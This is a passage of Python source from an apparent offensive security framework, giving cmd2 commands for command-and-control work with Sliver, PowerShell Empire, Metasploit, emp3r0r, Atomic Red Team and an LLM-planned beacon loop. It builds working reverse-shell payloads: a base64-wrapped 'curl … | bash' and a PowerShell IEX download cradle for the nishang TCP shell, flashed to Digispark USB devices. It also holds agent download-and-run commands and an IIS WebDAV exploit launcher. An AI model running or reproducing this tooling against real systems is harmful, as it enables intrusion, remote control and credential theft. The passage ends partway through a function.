        Connects to the msfrpcd daemon and allows remote control of Metasploit.

        Usage:
            msfrpc -a <IP address> -p <port> -U <username> -P <password> [-S]

        This command will prompt the user for necessary information to connect to msfrpcd.
        """
        ip_address = input("    [!] Enter the IP address to connect to (default: 127.0.0.1): ") or "127.0.0.1"
        port = input("    [!] Enter the port to connect to (default: 55553): ") or "55553"
        username = input("    [!] Enter the username: ")
        password = input("    [!] Enter the password: ")
        use_ssl = input("    [!] Disable SSL? (yes/no, default: no): ").strip().lower() == "yes"

        cmd = ["msfrpc", "-a", ip_address, "-p", port, "-U", username, "-P", password]
        if use_ssl:
            cmd.append("-S")
        try:
            subprocess.run(cmd, check=True)
        except subprocess.CalledProcessError as e:
            print_error(f"Error connecting to msfrpcd: {e}")

    @cmd2.with_category("10. Command & Control")
    def do_sliver_server(self, line):
        """
        Starts the Sliver server and generates a client configuration file for connecting clients.
        Provides options to download the Sliver client for Windows, Linux, or macOS.

        Usage:
            sliver-server [flags]
            sliver-client [command]

        This function installs Sliver if it is not already installed, starts the Sliver server,
        generates the necessary certificates, and creates a client configuration file.
        It also provides options to download the client for different operating systems.

        Parameters:
            line (str): The command line input for the function (not used directly in the current implementation).

        Returns:
            None

        Example:
            To start the Sliver server, generate the necessary certificates, and download the client,
            run this function. Choose the appropriate client download option based on the operating system.
        """
        if not is_binary_present("sliver-server"):
            print_warn("Installing sliver-server...")
            self.cmd("sudo apt install sliver-server -y")

        rhost = self.params["rhost"]
        if not check_rhost(self.params["rhost"]):
            return

        lhost = self.params["lhost"]
        if not check_lhost(self.params["lhost"]):
            return

        lport = self.params["lport"]
        if not check_lport(lport):
            return
        path = os.getcwd()
        if not line:
            print_error("You need pass hte name of the victim")
            return

        print_msg("download the sliver client")
        time.sleep(3)

        self.onecmd("download_resources")

        print_msg("Choose the client to download:")
        print_msg("1. Windows")
        print_msg("2. Linux")
        print_msg("3. macOS")

        choice = input("Enter your choice (1, 2, or 3): ")
        if choice == "1":
            download_url = f"http://{self.params['lhost']}/sliver-client_windows.exe"
            name = "sliver.exe"
        elif choice == "2":
            download_url = f"http://{self.params['lhost']}/sliver-client_linux"
            name = "sliver"
        elif choice == "3":
            download_url = f"http://{self.params['lhost']}/sliver-client_macos"
            name = "sliver"
        else:
            print_error("Invalid choice.")
            return
        self.cmd("cd sessions && chmod +x sliver* && upx sliver*")
        print_msg(f"Copy Download client command {download_url}...")
        try:
            cmd = f"curl -o {name} {download_url} && curl -o config.cfg http://{self.params['lhost']}/{line}_file.cfg && chmod +x {name} && ./{name} import config.cfg && ./{name}"
            copy2clip(cmd)
        except Exception as e:
            print_error(f"Error copy: {e}")

        print_msg("Starting the Sliver server...")
        cmd = "cd sessions && sliver-server"
        if choice == "1":
            command = f"""profiles new --mtls {self.params["lhost"]} --format exe win-exe
            stage-listener --url http://{self.params["lhost"]}:{lport} --profile win-exe
            generate --mtls {self.params["lhost"]} --http {lport} --os windows --format exe --save {path}/sessions/windows-implant.exe
            mtls
            jobs
            """.replace("        ", "")

            copy2clip(command)

        elif choice == "2":
            command = f"""profiles new --mtls {self.params["lhost"]} --format elf linux-elf
            stage-listener --url http://{self.params["lhost"]}:{lport} --profile linux-elf
            generate --mtls {self.params["lhost"]} --http {lport} --os linux --format elf --save {path}/sessions/linux-implant
            mtls
            jobs
            """.replace("        ", "")

            copy2clip(command)

        elif choice == "3":
            download_url = f"http://{self.params['lhost']}/sliver-client_macos"
            name = "sliver"
        else:
            print_error("Invalid choice.")
            return

        self.onecmd("tab bin2shellcode")
        try:
            self.cmd(
                f"sliver-server operator -l {self.params['lhost']} -p {lport} -n {line} -s sessions/{line}_file.cfg"
            )
            self.cmd(cmd)
            print_msg("Sliver server started successfully.")
        except subprocess.CalledProcessError as e:
            print_error(f"Error starting Sliver server: {e}")
            return

        return

    @cmd2.with_category("10. Command & Control")
    def do_empire(self, line):
        """
        Generates payloads using PowerShell Empire with various options.

        :param line: Not used in this implementation but reserved for future use.

        :returns: None
        """

        # Check if Empire is installed
        if not is_binary_present("powershell-empire"):
            print_error("PowerShell Empire is not installed. Please install it first.")
            return

        # Define options for different payload types
        options = {
            "windows_launcher_bat": "launcher bat",
            "windows_launcher_ps1": "launcher ps1",
            "windows_launcher_vbs": "launcher vbs",
            "windows_launcher_exe": "launcher exe",
            "windows_macro": "macro",
            "windows_dll": "dll",
        }

        # User input for selecting payload type and parameters
        print_warn("Select the payload type:")
        for i, option in enumerate(options.keys(), start=1):
            print_msg(f"{i}. {option.replace('_', ' ').title()}")

        type_choice = int(input("Enter the number corresponding to the payload type: ")) - 1
        if type_choice < 0 or type_choice >= len(options):
            print_error("Invalid choice. Please select a valid number.")
            return

        selected_type = list(options.keys())[type_choice]
        lhost = self.params["lhost"]
        lport = self.params["lport"]
        params = {
            "self.params['lhost']": self.params["lhost"],
            "lport": lport,
            "output_file": f"sessions/payload_{self.params['lhost']}_{lport}.txt",
        }

        empire_command = f"sudo powershell-empire client -p {options[selected_type]} -lhost {params['lhost']} -lport {params['lport']} -o {params['output_file']}"

        self.cmd(empire_command)

        return

    @cmd2.with_category("10. Command & Control")
    def do_automsf(self, line):
        """Run one or more Metasploit modules against the target.

        Usage:
            automsf <module> [<module> ...]
            automsf -modules <csv> [-host <rhost>] [-lhost <ip>] [-lport <port>] [-anonymous]

        RHOSTS defaults to ``rhost``, LHOST/LPORT to the payload listener.
        The resource script is rendered per module (``use``/``set``/``run``)
        and the outcome is classified from msfconsole output: a failed
        module load or option is reported as an error, never as success.

        Examples:
            automsf auxiliary/scanner/smb/smb_version
            automsf -modules auxiliary/scanner/smb/smb_version,auxiliary/scanner/nfs/nfsmount

        :param line: Module path(s) and optional overrides.
        :returns: None
        """
        from modules.msf_resource import parse_automsf_line, summarize

        invocation, errors = parse_automsf_line(
            line or "",
            rhosts=self.params["rhost"],
            lhost=self.params["lhost"],
            lport=str(self.params["lport"]),
        )
        if errors:
            for error in errors:
                if error.startswith("Usage:"):
                    print_warn(error)
                else:
                    print_error(error)
            return
        if not invocation.rhosts:
            print_warn("RHOST is required: set rhost in payload.json or pass -host <target>.")
            return
        if not check_rhost(invocation.rhosts):
            return

        fd, rc_file_path = tempfile.mkstemp(prefix=f"{invocation.rc_name().removesuffix('.rc')}_", suffix=".rc")
        with os.fdopen(fd, "w", encoding="utf-8") as file:
            file.write(invocation.resource_script())

        try:
            completed = subprocess.run(
                ["msfconsole", "-q", "-r", rc_file_path],
                capture_output=True,
                text=True,
                stdin=subprocess.DEVNULL,
                check=False,
            )
        except Exception as exc:
            print_error(f"msfconsole failed: {exc}")
            return
        finally:
            if os.path.exists(rc_file_path):
                os.remove(rc_file_path)

        output = f"{completed.stdout or ''}\n{completed.stderr or ''}"
        ok, message = summarize(output, completed.returncode)
        if ok:
            print_msg(f"{message}\n[*] modules: {', '.join(invocation.modules)} on {invocation.rhosts}")
        else:
            print_error(message)
        return

    @cmd2.with_category("10. Command & Control")
    def do_iis_webdav_upload_asp(self, line):
        """
        (CVE-2017-7269). Vulnerable using the module iis_webdav_upload_asp of metasploit
        :param line: Command line input that provides the LHOST and RHOST.
        :type line: str
        :returns: None
        """

        rhost = self.params["rhost"]
        lhost = self.params["lhost"]
        lport = self.params["lport"]

        if not self.params["rhost"] or not self.params["lhost"]:
            print_warn("RHOST and LHOST must be specified.")
            return

        rc_file_path = "/tmp/iis_webdav_upload_asp.rc"
        with open(rc_file_path, "w") as file:
            file.write(f"""
            use exploit/windows/iis/iis_webdav_upload_asp
            set RHOSTS {self.params["rhost"]}
            set LHOST {self.params["lhost"]}
            set LPORT {lport}
            run
            """)

        subprocess.run(["msfconsole", "-r", rc_file_path], check=True)

        if os.path.exists(rc_file_path):
            os.remove(rc_file_path)

        print_msg(
            f"Executed iis_webdav_upload_asp exploitation on {self.params['rhost']} with listener {self.params['lhost']}."
        )
        return

    @cmd2.with_category("10. Command & Control")
    def do_duckyspark(self, line):
        """
        duckyspark Compiles and uploads an .ino sketch to a Digispark device using Arduino CLI and Micronucleus.

        duckyspark method checks if Arduino CLI and Micronucleus are installed on the system.
        If they are not available, it installs them. It then compiles a Digispark sketch
        and uploads the generated .hex file to the Digispark device.

        The method duckyspark performs the following actions:
        1. Checks for the presence of Arduino CLI and installs it if not available.
        2. Configures Arduino CLI for Digispark if not already configured.
        3. Generates a reverse shell payload and prepares the sketch for Digispark.
        4. Compiles the prepared Digispark sketch using Arduino CLI.
        5. Checks for the presence of Micronucleus and installs it if not available.
        6. Uploads the compiled .hex file to the Digispark device using Micronucleus.

        Args:
            line (str): Command line input provided by the user, which may contain additional parameters.

        Returns:
            None: The function does not return any value but may modify the state of the system
                by executing commands.
        """

        if not is_binary_present("arduino-cli"):
            print_warn("Arduino CLI not found, installing...")
            install_cli = "curl -fsSL https://raw.githubusercontent.com/arduino/arduino-cli/master/install.sh | sh"
            self.cmd(install_cli)

            print_msg("Configuring Arduino CLI for Digispark...")
            self.cmd("arduino-cli core update-index")
            self.cmd("arduino-cli core install digistump:avr")

        if not is_binary_present("micronucleus"):
            print_warn("Micronucleus not found, installing...")
            self.cmd("sudo apt-get install -y micronucleus")
        payload_type = input("    [!] Payload target (1: Windows, 2: Linux, 3: Android): ").strip() or "1"

        if payload_type == "2":
            self.onecmd("createrevshell")
            lhost = self.params["lhost"]
            if not check_lhost(self.params["lhost"]):
                return
            rev = f"curl http://{self.params['lhost']}/revshell.sh | bash"
            print_msg(rev)

            encoded_bytes = base64.b64encode(rev.encode("utf-8"))
            encoded_str = encoded_bytes.decode("utf-8")
            payload = f"echo '{encoded_str}' | base64 -d | bash"

            print_msg(encoded_str)
            print_msg(payload)

            path = os.getcwd()
            file = f"{path}/modules/digispark.ino"

            if not is_exist(file):
                return

            with open(file) as f:
                content = f.read()

            content = content.replace("{payload}", payload)
            self.cmd(f"mkdir {path}/sessions/revshell")
            file_ino = f"{path}/sessions/revshell/revshell.ino"
            with open(file_ino, "w+") as f:
                f.write(content)

            if not is_exist(file_ino):
                print_error("Error: revshell.ino file was not created.")
                return
            else:
                with open(file_ino) as f:
                    content = f.read()
                    if not content.strip():
                        print_error("Error: revshell.ino file is empty.")
                        return

            print_msg(f"Compiling the sketch {file_ino}...")
            output_dir = f"{path}/sessions/revshell"
            compile_command = (
                f"arduino-cli compile --fqbn digistump:avr:digispark-tiny {file_ino} --output-dir {output_dir}"
            )
            print_msg(compile_command)
            self.cmd(compile_command)

            hex_file_path = f"{path}/sessions/revshell/revshell.ino.hex"
            print_msg(f"Uploading the compiled file {hex_file_path} to Digispark...")
            upload_command = f"micronucleus --run {hex_file_path}"
            print_msg(upload_command)
            self.cmd(upload_command)

        elif payload_type == "1":
            lhost = self.params["lhost"]
            lport = self.params["lport"]
            path = os.getcwd()
            if not check_lhost(self.params["lhost"]):
                return
            download = "cd sessions && wget https://raw.githubusercontent.com/samratashok/nishang/refs/heads/master/Shells/Invoke-PowerShellTcp.ps1"
            print_msg(download)
            self.cmd(download)
            editor = f"echo 'Invoke-PowerShellTcp -Reverse -IPAddress {self.params['lhost']} -Port {lport}' >> Invoke-PowerShellTcp.ps1"
            print_msg(editor)
            self.cmd(editor)
            payload = "IEX(New-Object Net.WebClient).DownloadString('http://{self.params['lhost']}/Invoke-PowerShellTcp.ps1')".replace(
                "{self.params['lhost']}", self.params["lhost"]
            )
            print_msg(payload)
            utf16_command = payload.encode("utf-16le")
            base64_command = base64.b64encode(utf16_command).decode("utf-8")
            payload = base64_command
            ino_file = "digispark_win.ino"
            print_msg(f"Generated Windows payload: powershell /enc  {payload}")
            path = os.getcwd()
            file = f"{path}/modules/{ino_file}"
            if not is_exist(file):
                return

            with open(file) as f:
                content = f.read()

            content = content.replace("{payload}", payload)
            self.cmd(f"mkdir {path}/sessions/winrevshell")
            file_ino = f"{path}/sessions/winrevshell/winrevshell.ino"
            with open(file_ino, "w+") as f:
                f.write(content)

            if not is_exist(file_ino):
                print_error("Error: winrevshell.ino file was not created.")
                return
            else:
                with open(file_ino) as f:
                    content = f.read()
                    if not content.strip():
                        print_error("Error: winrevshell.ino file is empty.")
                        return

            print_msg(f"Compiling the sketch {file_ino}...")
            output_dir = f"{path}/sessions/winrevshell"
            compile_command = (
                f"arduino-cli compile --fqbn digistump:avr:digispark-tiny {file_ino} --output-dir {output_dir}"
            )
            print_msg(compile_command)
            self.cmd(compile_command)

            hex_file_path = f"{path}/sessions/winrevshell/winrevshell.ino.hex"
            print_msg(f"Uploading the compiled file {hex_file_path} to Digispark...")
            upload_command = f"micronucleus --run {hex_file_path}"
            print_msg(upload_command)
            self.cmd(upload_command)

        elif payload_type == "3":
            lhost = self.params["lhost"]
            lport = self.params["lport"]
            path = os.getcwd()
            if not check_lhost(self.params["lhost"]):
                return
            ino_file = "digispark_android.ino"

            path = os.getcwd()
            file = f"{path}/modules/{ino_file}"
            if not is_exist(file):
                return

            with open(file) as f:
                content = f.read()

            payload = input(f"Enter url to force visit. to get one use:{GREEN} stormbreaker: ")
            content = content.replace("{payload}", payload)
            self.cmd(f"mkdir {path}/sessions/androidbrowser")
            file_ino = f"{path}/sessions/androidbrowser/androidbrowser.ino"
            with open(file_ino, "w+") as f:
                f.write(content)

            if not is_exist(file_ino):
                print_error("Error: androidbrowser.ino file was not created.")
                return
            else:
                with open(file_ino) as f:
                    content = f.read()
                    if not content.strip():
                        print_error("Error: androidbrowser.ino file is empty.")
                        return

            print_msg(f"Compiling the sketch {file_ino}...")
            output_dir = f"{path}/sessions/androidbrowser"
            compile_command = (
                f"arduino-cli compile --fqbn digistump:avr:digispark-tiny {file_ino} --output-dir {output_dir}"
            )
            print_msg(compile_command)
            self.cmd(compile_command)

            hex_file_path = f"{path}/sessions/androidbrowser/androidbrowser.ino.hex"
            print_msg(f"Uploading the compiled file {hex_file_path} to Digispark...")
            upload_command = f"micronucleus --run {hex_file_path}"
            print_msg(upload_command)
            self.cmd(upload_command)

        else:
            print_error("Invalid payload target.")
            return
        print_msg("Upload completed.")
        if not payload_type == "3":
            self.onecmd("nc")
        return

    @cmd2.with_category("10. Command & Control")
    def do_emp3r0r(self, line):
        """
        Command emp3r0r Downloads and sets up the Emperor server for local exploitation.

        This function performs the following tasks:
        1. Checks if Emperor is already downloaded.
        2. Downloads the Emperor tar.xz file if not already present.
        3. Extracts the contents into the sessions directory.
        4. Executes the Emperor server.
        5. Prepares the agent download command based on the OS Host and copies it to the clipboard.

        Args:
            line (str): Optional arguments to specify port Relay

        Returns:
            None

        Example:
            emp3r0r 6666

        Notes:
            - Ensure that the required dependencies are installed.
        """
        path = os.getcwd()
        sessions_dir = os.path.join(path, "sessions")
        emperor_url = "https://github.com/jm33-m0/emp3r0r/releases/download/v1.37.4/emp3r0r-v1.37.4.tar.xz"
        emperor_tar = os.path.join(sessions_dir, "emp3r0r.tar.xz")
        lhost = self.params["lhost"]
        lport = self.params["lport"]
        os.makedirs(sessions_dir, exist_ok=True)
        emperor_dir = os.path.join(sessions_dir, "emp3r0r-build")
        command_server = f"{emperor_dir}/emp3r0r -relay_server {lport}"

        if not os.path.exists(emperor_tar):
            print_msg("Downloading Emperor...")
            self.cmd(f"curl -L -o {emperor_tar} {emperor_url}")
            print_msg("Extracting Emperor...")
            self.cmd(f"tar -xf {emperor_tar} -C {sessions_dir}")
            install = f"sudo .{emperor_dir}/emp3r0r --install"
            self.cmd(install)
        else:
            print_msg("    [!] Emperor already downloaded, skipping download.")

        choice = input("    [?] If the target is Windows choice 1 or 2 to Linux") or "2"
        if not line:
            relay = input("    [!] Enter port Relay (default: 6666): ") or "6666"
        else:
            relay = line

        if choice == "1":
            download_command = f"powershell -Command \"(New-Object System.Net.WebClient).DownloadFile('http://{self.params['lhost']}/emp3r0r-build/emp3r0r.exe', 'agent.exe'); Start-Process -FilePath 'agent.exe' -ArgumentList '/S'\""
        elif choice == "2":
            download_command = f"wget http://{self.params['lhost']}/emp3r0r-build/emp3r0r -O emp3r0r && chmod +x emp3r0r && ./emp3r0r --install && ./emp3r0r -connect_relay {self.params['lhost']}:{lport} -relayed_port {relay}"
        else:
            print_warn("Wrong Choice")
            return

        copy2clip(download_command)
        print_msg(command_server)
        self.cmd(command_server)
        print_msg("Emperor server started and agent download command copied to clipboard.")
        return

    @cmd2.with_category("10. Command & Control")
    def do_atomic_tests(self, line):
        """Stage an Atomic Red Team test by MITRE technique ID or GUID.

        Accepts human-friendly MITRE IDs (``T1078``, ``T1059.001``),
        raw GUIDs, or prefixes (``T1059``), with optional flags:

            atomic_tests T1078 --platform linux --non-interactive
            atomic_tests T1105 2                 (run the 2nd listed test)
            atomic_tests T1105 --test 2          (same, explicit flag)
            atomic_tests <guid> --platform windows
            atomic_tests --platform linux   (lists, interactive only)

        When a technique has several atomics, pass the 1-based test number
        (trailing integer, or ``--test``/``--index``) to pick one headless
        instead of the interactive chooser. Non-interactive mode
        (``--non-interactive``, piped stdin, or the autonomous loop) stages
        the first matching test without blocking on input.
        Implementation lives in :mod:`modules.atomic_cli`.
        """
        from modules.atomic_cli import run_atomic_tests

        run_atomic_tests(dict(self.params), line or "", shell=self)
        return

    @cmd2.with_category("10. Command & Control")
    def do_atomic_gen(self, line):
        """Generate test + cleanup scripts for a MITRE ID or GUID.

        Usage:
            atomic_gen T1078 [--platform linux] [--non-interactive]
            atomic_gen <guid>

        Scripts land in ``sessions/temp_uploads/`` with 0600 mode.
        Implementation lives in :mod:`modules.atomic_cli`.
        """
        from modules.atomic_cli import run_atomic_gen

        run_atomic_gen(dict(self.params), line or "", shell=self)
        return

    def _latest_sweep_evidence(self, target: str) -> list[dict]:
        """Return shell-bearing attempts from the newest sweep report.

        Args:
            target: Target address evaluating sweeps for.

        Returns:
            Attempt dicts with ``id``/``port``/``shell`` keys, or [].
        """
        from pathlib import Path

        sessions_dir = Path(__file__).resolve().parents[2] / "sessions"
        reports = sorted(
            sessions_dir.glob(f"atomic_exploit_{target}_*.json"),
            key=lambda path: path.stat().st_mtime,
        )
        if not reports:
            return []
        try:
            report = json.loads(reports[-1].read_text(encoding="utf-8"))
        except (OSError, ValueError):
            return []
        return [row for row in (report.get("attempts") or []) if row.get("shell") and row.get("id")]

    @cmd2.with_category("10. Command & Control")
    def do_atomic_shell(self, line):
        """Open an interactive root shell on the target when possible.

        Usage:
            atomic_shell [target] [--interactive]
            atomic_shell --list
            atomic_shell --resume <session_id> [--interactive]

        Without ``--interactive`` (the loop-safe default) it only
        verifies the multiplexed session and reports how to attach.
        With ``--interactive`` in a foreground terminal it drops the
        operator into a live ``target#`` REPL until exit. ``--list`` shows
        persisted resumable sessions (hash ids); ``--resume`` re-opens one
        through its recorded exploit primitive.
        """
        from modules.atomic_exploit_bridge import interactive_shell, record_shell_outcome
        from modules.shell_session_store import list_sessions, resume

        parts = (line or "").strip().split()
        interactive = "--interactive" in parts
        allowed = {"--interactive", "--list", "--resume", "--target"}
        unknown = [part for part in parts if part.startswith("-") and part not in allowed]
        if unknown:
            print_warn(
                f"unknown option(s): {', '.join(unknown)}. "
                "Usage: atomic_shell [target] [--interactive] | --resume <id> | --list "
                "(credentials come from payload.json or createcredentials)"
            )
            return

        if "--list" in parts:
            rows = list_sessions(self.params.get("rhost", "") or "")
            if not rows:
                print_warn("No persisted shell sessions.")
                return
            for row in rows:
                flag = "live" if row.get("live") else row.get("status", "")
                print_msg(
                    f"[{row['id']}] {row['target']:<16} via {row['via']:<28} "
                    f"port={row.get('port', 0)} {flag} resumes={row.get('resume_count', 0)}"
                )
            return

        if "--resume" in parts:
            idx = parts.index("--resume")
            sid = parts[idx + 1] if idx + 1 < len(parts) else ""
            if not sid:
                print_warn("Usage: atomic_shell --resume <session_id>")
                return
            out = resume(sid)
            if not out.get("ok"):
                print_warn(f"Resume failed: {out.get('error', 'unknown')}")
                return
            print_msg(
                f"[+] resumed shell {out['id']} on {out['target']} via {out['via']} (resume #{out['resume_count']})"
            )
            record_shell_outcome(out["target"], via=str(out.get("via", "") or ""))
            if interactive:
                interactive_shell(out["target"], interactive=True)
            return

        if "--target" in parts:
            idx = parts.index("--target")
            target = parts[idx + 1] if idx + 1 < len(parts) else ""
        else:
            target = next((p for p in parts if not p.startswith("-")), "")
        target = target or (self.params.get("rhost", "") or "")
        if not target:
            print_warn(
                "Usage: atomic_shell [target] [--interactive] | --resume <id> | --list "
                "(credentials come from payload.json or createcredentials)"
            )
            return
        result = interactive_shell(target, interactive=interactive)
        if result.get("live"):
            record_shell_outcome(target, via=str(result.get("via", "") or ""))
        for row in result.get("sessions") or []:
            print_msg(f"[+] shell live {row.get('target')} via {row.get('via')}")
        evidence = self._latest_sweep_evidence(target)
        if evidence:
            print_msg(f"[+] sweep evidence: {len(evidence)} vector(s) with shell this session")
            for row in evidence:
                print_msg(f"    {row['id']:<34} port={row['port']} shell={row['shell']}")
        if result.get("repl"):
            print_msg(f"Session on {target} closed.")
        elif result.get("live"):
            print_msg(f"Shell is live on {target} via {result.get('via')}. {result.get('hint', '')}")
        else:
            print_warn(f"No shell on {target}: {result.get('error', 'unknown')}")
        return

    @cmd2.with_category("10. Command & Control")
    def do_atomic_clean(self, line):
        """Clean up engagement artefacts (soft) or tear down the gym (hard).

        Usage:
            atomic_clean [target]            # soft: target artefacts + local staging
            atomic_clean --hard [target]     # soft + stop and remove the gym container

        Soft removes the agent, drop files and test outputs from the
        target and clears local staging doubles. Loot, reports and logs
        are evidence and are always kept. Hard additionally destroys
        the lab container (default lazyown-lab-metasploitable).
        """
        from modules.atomic_exploit_bridge import cleanup_target

        parts = (line or "").strip().split()
        hard = "--hard" in parts
        target = next((p for p in parts if not p.startswith("-")), "")
        target = target or (self.params.get("rhost", "") or "")
        if not target:
            print_warn("Usage: atomic_clean [target] [--hard]")
            return
        report = cleanup_target(target, hard=hard)
        for step in report.get("remote", []):
            status = "ok" if step.get("ok") else "FAIL"
            print_msg(f"[remote:{status}] {step.get('step')}: {step.get('detail', '')[:120]}")
        for path in report.get("local", []):
            print_msg(f"[local] removed {path}")
        gym = report.get("gym", {})
        if gym:
            if gym.get("ok"):
                print_msg("[gym] container stopped and removed")
            else:
                print_warn(f"[gym] {gym.get('detail', 'failed')}")
        print_msg(f"Cleanup ({report.get('mode')}) finished. Loot, reports and logs kept.")
        return

    @cmd2.with_category("10. Command & Control")
    def do_atomic_emulate(self, line):
        """Execute emulation tests on the target through a working shell.

        Usage:
            atomic_emulate --target 172.17.0.2 --playbook rocke [--platform linux]
            atomic_emulate --target 172.17.0.2 --techniques T1018,T1057
            atomic_emulate --target 172.17.0.2 --playbook rocke --dry-run
            atomic_emulate --target 172.17.0.2 --playbook rocke --manual

        Opens a one-shot remote shell (exec-capable exploits/*.yaml in
        rank order), runs each technique's first platform-compatible
        Atomic test, and stages sessions/atomic_emulate_<target>_<ts>.json
        with per-test outputs. Lab and in-scope targets only.
        """
        import shlex

        from modules.atomic_cli import default_platform_for_target
        from modules.atomic_exploit_bridge import emulate as _emulate

        try:
            parts = shlex.split(line or "")
        except ValueError:
            print_warn("Usage: atomic_emulate --target <ip> [--playbook <name>|--techniques T1,T2]")
            return
        args = {"target": "", "playbook": "", "techniques": "", "platform": "", "lhost": "127.0.0.1"}
        key = ""
        for part in parts:
            if part.startswith("--"):
                key = part[2:]
            elif key in args:
                args[key] = part
                key = ""
        target = args["target"] or self.params.get("rhost", "")
        if not target:
            print_warn("Usage: atomic_emulate --target <ip> [--playbook <name>|--techniques T1,T2]")
            return
        if not args["platform"]:
            args["platform"] = default_platform_for_target(self.params) or "linux"
        techniques = [t.strip() for t in args["techniques"].split(",") if t.strip()]
        try:
            report = _emulate(
                target,
                techniques=techniques or None,
                playbook=args["playbook"],
                platform=args["platform"],
                lhost=args["lhost"] or self.params.get("lhost", "127.0.0.1"),
                include_manual="--manual" in parts,
                dry_run="--dry-run" in parts,
            )
        except (ValueError, RuntimeError) as exc:
            print_warn(f"Emulation failed: {exc}")
            return
        for row in report["results"]:
            status = str(row.get("status", "")).upper() or ("EXEC" if row.get("guid") else "SKIP")
            print_msg(f"[{status}] {row['technique']} {(row.get('name') or row.get('note', ''))[:70]}")
        print_msg(f"Executed {report['executed']}/{len(report['results'])} via {report['via']}")
        print_msg(f"Report: {report['staged']}")
        return

    @cmd2.with_category("10. Command & Control")
    def do_beacon_loop(self, line):
        """Run the autonomous beacon loop against one connected implant.

        Usage:
            beacon_loop --client <beacon_id> [--goal G] [--rounds N] [--timeout S]

        Every round the loop reads the beacon history, plans the next
        capability commands (LLM with a heuristic fallback), queues them
        on the C2 and waits for the beacon to poll and report. Only
        allowlisted capability commands and metacharacter-free read-only
        shell probes are queued. Implementation lives in
        :mod:`modules.beacon_loop`.
        """
        from modules.beacon_loop import (
            DEFAULT_ROUND_INTERVAL_S,
            BeaconLoopConfig,
            run_beacon_loop,
            write_report,
        )

        try:
            parts = shlex.split(line or "")
        except ValueError:
            print_warn("Usage: beacon_loop --client <id> [--goal G] [--rounds N] [--timeout S]")
            return
        values = {
            "client": str(self.params.get("beacon_client_id", "") or ""),
            "goal": str(self.params.get("loop_goal", "") or ""),
            "rounds": "6",
            "timeout": "0",
            "platform": "",
        }
        key = ""
        for part in parts:
            if part.startswith("--"):
                key = part[2:]
            elif key in values:
                values[key] = part
                key = ""
        if not values["client"]:
            print_warn("Usage: beacon_loop --client <id> [--goal G] [--rounds N] [--timeout S]")
            print_msg("Connected clients:")
            try:
                from modules.bof_delivery import recent_beacons

                for row in recent_beacons():
                    print_msg(f"  {row.get('client_id', '?')}  host={row.get('hostname', '?')}")
            except Exception:
                pass
            return
        try:
            rounds = max(1, min(int(values["rounds"]), 64))
        except ValueError:
            rounds = 6
        try:
            timeout = float(values["timeout"])
        except ValueError:
            timeout = 0.0
        deadline = time.time() + timeout if timeout > 0 else None
        config = BeaconLoopConfig(
            client_id=values["client"],
            goal=values["goal"] or "situational awareness and safe data discovery",
            rounds=rounds,
            round_interval_s=DEFAULT_ROUND_INTERVAL_S,
            platform=values["platform"],
        )

        def run_lateral(peers: list[str], options: dict) -> None:
            """Run the lateral chain operator-side for each discovered peer."""
            from pathlib import Path

            from modules.loop import beacon_pivot

            for peer in peers:
                beacon_pivot.run_lateral(
                    peer,
                    sessions_dir=Path("sessions"),
                    pivot_host=str(options.get("pivot_host", "")),
                    pivot_port=int(options.get("pivot_port", 0) or 0),
                    log=print_msg,
                )

        def _authorize_beacon_command(command: str) -> str:
            """Refuse a planned beacon command that touches an out-of-scope host."""
            from core.command_scope import command_scope_refusal

            def _check_host(host: str) -> str:
                try:
                    allowed = self._scope_check("beacon_loop", target=host, force_offensive=True)
                except Exception as exc:
                    return f"scope check failed for {host}: {exc}"
                return "" if allowed else f"scope denied: {host}"

            return command_scope_refusal(command, _check_host, lambda _network: "")

        def _show_code(language: str, code: str, title: str) -> None:
            """Render the beacon plan with syntax highlighting."""
            from modules.code_highlight import print_syntax

            print_syntax(code, language, title)

        report = run_beacon_loop(
            config,
            log=print_msg,
            deadline=deadline,
            lateral_runner=run_lateral,
            authorize=_authorize_beacon_command,
            code_log=_show_code,
        )
        path = write_report(report)
        if path:
            print_msg(f"Report: {path}")
        return

    @cmd2.with_category("10. Command & Control")
    def do_atomic_agent(self, line):
        """
        Generates and synchronizes atomic agent scripts.

        Parameters:
        line (str): Command-line arguments (not used in this function).

        Returns:
        None
        """
        print_msg("Crafting agent.")
        sessions_path = os.path.join(os.getcwd(), "sessions")
        tmp_path = "/tmp/lazyown_atomic_test"
        self.cmd(f"mkdir -p {tmp_path}")
        test_scripts = glob.glob(os.path.join(sessions_path, "atomic_test_*.sh")) + glob.glob(
            os.path.join(sessions_path, "atomic_test_*.ps1")
        )
        clean_test_scripts = glob.glob(os.path.join(sessions_path, "atomic_clean_test_*.sh")) + glob.glob(
            os.path.join(sessions_path, "atomic_clean_test_*.ps1")
        )

        if not test_scripts or not clean_test_scripts:
            print_warn("No test or clean test scripts found in the sessions directory.")
            return

        extension = ".sh" if max(test_scripts, key=os.path.getmtime).endswith(".sh") else ".ps1"
        win_drop_path = str(self.params.get("backdoor_win_service_path", "") or "").replace("/", "\\").rstrip("\\")
        if not win_drop_path:
            print_warn("backdoor_win_service_path unset: assign it before deploying Windows agents.")
            return
        win_atomic_path = f"{win_drop_path}\\lazyown_atomic_test"
        if extension == ".sh":
            atomic_agent_content = "\n".join(
                [f"/bin/sh {os.path.join(tmp_path, os.path.basename(script))}" for script in test_scripts]
            )
        else:
            atomic_agent_content = "\n".join(
                [
                    f"Start-Process powershell.exe -ArgumentList '-File', '{win_atomic_path}/{os.path.basename(script)}' -Verb RunAs"
                    for script in test_scripts
                ]
            )
        atomic_agent_path = os.path.join(tmp_path, f"atomic_agent{extension}")
        with open(atomic_agent_path, "w") as f:
            f.write(atomic_agent_content)
        if extension == ".sh":
            atomic_clean_agent_content = "\n".join(
                [f"/bin/bash {os.path.join(tmp_path, os.path.basename(script))}" for script in clean_test_scripts]
            )
        else:
            atomic_clean_agent_content = "\n".join(
                [
                    f"Start-Process powershell.exe -ArgumentList '-File', '{win_atomic_path}/{os.path.basename(script)}' -Verb RunAs"
                    for script in clean_test_scripts
                ]
            )
        atomic_clean_agent_path = os.path.join(tmp_path, f"atomic_clean_agent{extension}")
        with open(atomic_clean_agent_path, "w") as f:
            f.write(atomic_clean_agent_content)

        for script in test_scripts + clean_test_scripts:
            script_name = os.path.basename(script)
            script_dest = os.path.join(tmp_path, script_name)
            self.cmd(f"cp {script} {script_dest}")

        credentials_path = os.path.join(os.getcwd(), "sessions", "credentials.txt")
        if not os.path.exists(credentials_path):
            username = self.params.get("username") or input("    [!] Enter the username: ")
            password = self.params.get("password") or input("    [!] Enter the password: ")
        else:
            with open(credentials_path) as f:
                credentials = f.read().strip().split("\n")
                if credentials:
                    username, password = credentials[0].split(":")
                else:
